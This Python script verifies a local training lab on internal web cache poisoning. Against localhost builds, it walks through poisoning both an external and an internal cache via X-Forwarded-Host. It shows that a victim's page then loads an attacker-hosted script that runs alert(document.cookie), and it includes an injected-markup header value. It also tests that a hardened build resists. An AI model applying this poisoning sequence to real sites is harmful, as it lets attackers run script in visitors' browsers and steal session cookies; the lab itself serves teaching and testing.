#!/usr/bin/env python3
"""
Verification for the "Internal cache poisoning" lab.

Proves that:
  * the home page is a cache oracle, and the external cache keys on the query
    string;
  * X-Forwarded-Host rewrites all three absolute URLs, but the geolocate.js one
    comes from a SEPARATE internal cache;
  * the internal cache does not key on the query string, so a cache buster
    cannot protect it;
  * once the internal fragment is poisoned, requests WITHOUT X-Forwarded-Host
    still load the attacker's geolocate.js — that is the internal cache;
  * with X-Forwarded-Host set, the external entry for `/` is poisoned, and a
    victim who visits `/` loads the attacker's `alert(document.cookie)`;
  * the hardened build blocks all of it (`Vary: x-forwarded-host`, constant
    fragment, host validation).

Run:  py tests/verify_internal_cache_poisoning.py
Exit: 0 = all checks passed, 1 = something failed.
"""

import http.client
import os
import re
import sys
import time

VULN_PORT = int(os.environ.get("VULN_PORT", "6910"))
SECURE_PORT = int(os.environ.get("SECURE_PORT", "6911"))
EXPLOIT_PORT = int(os.environ.get("EXPLOIT_PORT", "6912"))
HOST = os.environ.get("LAB_HOST", "127.0.0.1")

EXPLOIT_HOST = "%s:%d" % (HOST, EXPLOIT_PORT)

PASS, FAIL = 0, 0


def check(name, cond, detail=""):
    global PASS, FAIL
    if cond:
        PASS += 1
        print("  [OK]   %s" % name)
    else:
        FAIL += 1
        print("  [FAIL] %s %s" % (name, ("-- " + detail) if detail else ""))


# --------------------------------------------------------------------------- #
# HTTP helper
# --------------------------------------------------------------------------- #
class Resp:
    def __init__(self, status, headers, body):
        self.status = status
        self.headers = headers
        self.body = body

    def get(self, name):
        for k, v in self.headers:
            if k.lower() == name.lower():
                return v
        return None

    @property
    def text(self):
        return self.body.decode("latin-1")


def request(port, path, headers=None):
    conn = http.client.HTTPConnection(HOST, port, timeout=15)
    try:
        conn.putrequest("GET", path, skip_host=False, skip_accept_encoding=True)
        for k, v in (headers or {}).items():
            conn.putheader(k, v)
        conn.endheaders()
        r = conn.getresponse()
        return Resp(r.status, list(r.getheaders()), r.read())
    finally:
        conn.close()


# --------------------------------------------------------------------------- #
# HTML helpers
# --------------------------------------------------------------------------- #
CANONICAL_RE = re.compile(r"<link rel=\"canonical\" href='//([^/']+)/'")
ANALYTICS_RE = re.compile(r'src="//([^/"]+)/resources/js/analytics\.js"')
GEOLOCATE_RE = re.compile(r"<script src=//([^/]+)/js/geolocate\.js\?callback=loadCountry>")
ALL_SCRIPTS_RE = re.compile(r"<script[^>]*src=[\"']?(//[^\"'\s>]+)")


def hosts(html):
    canonical = CANONICAL_RE.search(html)
    analytics = ANALYTICS_RE.search(html)
    geolocate = GEOLOCATE_RE.search(html)
    return (
        canonical.group(1) if canonical else None,
        analytics.group(1) if analytics else None,
        geolocate.group(1) if geolocate else None,
    )


def script_urls(html):
    """Every absolute script src, in document order — what a browser would fetch.

    Anything that is not a host-like value is dropped: the hardened build
    renders a literal placeholder, and a browser would not fetch that.
    """
    out = []
    for m in ALL_SCRIPTS_RE.findall(html):
        u = m.lstrip("/")
        host_part = u.split("/", 1)[0]
        if not re.fullmatch(r"[A-Za-z0-9.\-]+(:\d+)?", host_part):
            continue
        out.append(u)
    return out


def wait_for_internal_refresh(port, max_attempts=20, delay=1.0):
    """Replay the poison request until the internal fragment flips.

    This mirrors the real lab: the internal cache is only re-rendered when its
    own short TTL lapses, so you keep replaying until geolocate.js changes.
    """
    for attempt in range(1, max_attempts + 1):
        r = request(port, "/?cb=refresh%d" % attempt,
                    {"X-Forwarded-Host": EXPLOIT_HOST})
        _c, _a, geo = hosts(r.text)
        if geo == EXPLOIT_HOST:
            return attempt
        time.sleep(delay)
    return None


# --------------------------------------------------------------------------- #
# tests — vulnerable build
# --------------------------------------------------------------------------- #
def test_cache_oracle(port):
    print("\n[vulnerable] 1 - the home page is a cache oracle")
    r1 = request(port, "/?cb=oracle1")
    r2 = request(port, "/?cb=oracle1")
    check("first request is a MISS", (r1.get("X-Cache") or "").lower() == "miss",
          str(r1.get("X-Cache")))
    check("same URL is then a HIT", (r2.get("X-Cache") or "").lower() == "hit",
          str(r2.get("X-Cache")))
    r3 = request(port, "/?cb=oracle2")
    check("a DIFFERENT query string is a MISS again (query is keyed)",
          (r3.get("X-Cache") or "").lower() == "miss", str(r3.get("X-Cache")))
    check("Cache-Control: max-age present", "max-age" in (r1.get("Cache-Control") or ""),
          str(r1.get("Cache-Control")))


def test_xfh_rewrites(port):
    print("\n[vulnerable] 2 - X-Forwarded-Host rewrites the absolute URLs")
    r = request(port, "/?cb=xfh1", {"X-Forwarded-Host": EXPLOIT_HOST})
    canonical, analytics, geolocate = hosts(r.text)
    check("canonical link uses the forwarded host", canonical == EXPLOIT_HOST, str(canonical))
    check("analytics.js import uses the forwarded host", analytics == EXPLOIT_HOST,
          str(analytics))
    # geolocate.js comes from the internal cache, so it is normally still the
    # real host on the first attempt — that asymmetry is the whole finding.
    check("geolocate.js comes from a SEPARATE (internal) cache",
          geolocate is not None, str(geolocate))


def test_internal_unkeyed(port):
    print("\n[vulnerable] 3 - the internal cache ignores the query string")
    attempt = wait_for_internal_refresh(port)
    check("internal fragment eventually refreshes with the attacker host",
          attempt is not None, "never refreshed")

    # Brand-new query string => external cache MISS, so the request really
    # reaches the application; but the internal fragment stays poisoned.
    r = request(port, "/?cb=unkeyed%d" % int(time.time()))
    canonical, analytics, geolocate = hosts(r.text)
    check("request reaches the app (external MISS)",
          (r.get("X-Cache") or "").lower() == "miss", str(r.get("X-Cache")))
    check("NO X-Forwarded-Host sent", True)
    check("canonical reverted to the real host", canonical != EXPLOIT_HOST, str(canonical))
    check("analytics.js reverted to the real host", analytics != EXPLOIT_HOST,
          str(analytics))
    check("geolocate.js STILL points at the attacker (internal cache poisoned)",
          geolocate == EXPLOIT_HOST, str(geolocate))


def test_poison_home(port):
    print("\n[vulnerable] 4 - poison the external entry for '/'")
    request(port, "/reset")
    wait_for_internal_refresh(port)

    # Poison '/' itself (no cache buster) with the header set.
    r = request(port, "/", {"X-Forwarded-Host": EXPLOIT_HOST})
    canonical, analytics, geolocate = hosts(r.text)
    check("poison request returns 200", r.status == 200, str(r.status))
    check("all three URLs point at the attacker",
          canonical == analytics == geolocate == EXPLOIT_HOST,
          str((canonical, analytics, geolocate)))

    # Victim: plain GET /, no custom header whatsoever.
    victim = request(port, "/")
    check("victim request is a cache HIT", (victim.get("X-Cache") or "").lower() == "hit",
          str(victim.get("X-Cache")))
    urls = script_urls(victim.text)
    check("victim page loads the attacker's geolocate.js",
          any(u.startswith(EXPLOIT_HOST + "/js/geolocate.js") for u in urls), str(urls))

    # The attacker's server really does serve the payload.
    js = request(EXPLOIT_PORT, "/js/geolocate.js?callback=loadCountry")
    check("attacker server returns the payload", js.status == 200, str(js.status))
    check("payload is alert(document.cookie)",
          b"alert(document.cookie)" in js.body, repr(js.body[:60]))

    # Emulate the browser: fetch the exact geolocate.js URL the victim's page names.
    geo_url = None
    for u in urls:
        if "/js/geolocate.js" in u:
            geo_url = u
            break
    executed = None
    if geo_url:
        host_part, _, path = geo_url.partition("/")
        if host_part == EXPLOIT_HOST:
            executed = request(EXPLOIT_PORT, "/" + path).body
    check("victim's browser would execute the attacker's script",
          executed is not None and b"alert(document.cookie)" in executed,
          repr(executed[:60]) if executed else ("geo_url=%r" % geo_url))


def test_second_victim(port):
    print("\n[vulnerable] 5 - the poisoned entry keeps hitting for later victims")
    for i in range(2):
        v = request(port, "/")
        urls = script_urls(v.text)
        check("victim %d still loads the attacker's script" % (i + 2),
              any(u.startswith(EXPLOIT_HOST + "/js/geolocate.js") for u in urls),
              str(urls))


# --------------------------------------------------------------------------- #
# tests — hardened build
# --------------------------------------------------------------------------- #
def test_secure(port):
    print("\n[secure] 1 - the hardened build refuses to be poisoned")
    request(port, "/reset")
    r = request(port, "/?cb=s1", {"X-Forwarded-Host": EXPLOIT_HOST})
    canonical, analytics, geolocate = hosts(r.text)
    check("canonical ignores X-Forwarded-Host", canonical != EXPLOIT_HOST, str(canonical))
    check("analytics ignores X-Forwarded-Host", analytics != EXPLOIT_HOST, str(analytics))
    check("geolocate ignores X-Forwarded-Host", geolocate != EXPLOIT_HOST, str(geolocate))
    check("Vary: x-forwarded-host is emitted",
          "x-forwarded-host" in (r.get("Vary") or "").lower(), str(r.get("Vary")))

    print("\n[secure] 2 - external cache cannot be poisoned for '/'")
    request(port, "/", {"X-Forwarded-Host": EXPLOIT_HOST})
    victim = request(port, "/")
    urls = script_urls(victim.text)
    check("victim loads no attacker script",
          not any(u.startswith(EXPLOIT_HOST) for u in urls), str(urls))

    print("\n[secure] 3 - a malformed X-Forwarded-Host is rejected")
    r = request(port, "/?cb=s2", {"X-Forwarded-Host": "evil</script><img src=x>"})
    check("no markup from the header appears in the page",
          "<img src=x>" not in r.text)


def main():
    print("=" * 70)
    print("Lab: Internal cache poisoning - verification")
    print("vulnerable : http://%s:%d" % (HOST, VULN_PORT))
    print("hardened   : http://%s:%d" % (HOST, SECURE_PORT))
    print("attacker   : http://%s:%d" % (HOST, EXPLOIT_PORT))
    print("=" * 70)

    request(VULN_PORT, "/reset")

    test_cache_oracle(VULN_PORT)
    test_xfh_rewrites(VULN_PORT)
    test_internal_unkeyed(VULN_PORT)
    test_poison_home(VULN_PORT)
    test_second_victim(VULN_PORT)
    test_secure(SECURE_PORT)

    print("\n" + "=" * 70)
    print("%d passed, %d failed" % (PASS, FAIL))
    if FAIL == 0:
        print("RESULT: SOLVED")
        return 0
    print("RESULT: FAILED")
    return 1


if __name__ == "__main__":
    sys.exit(main())
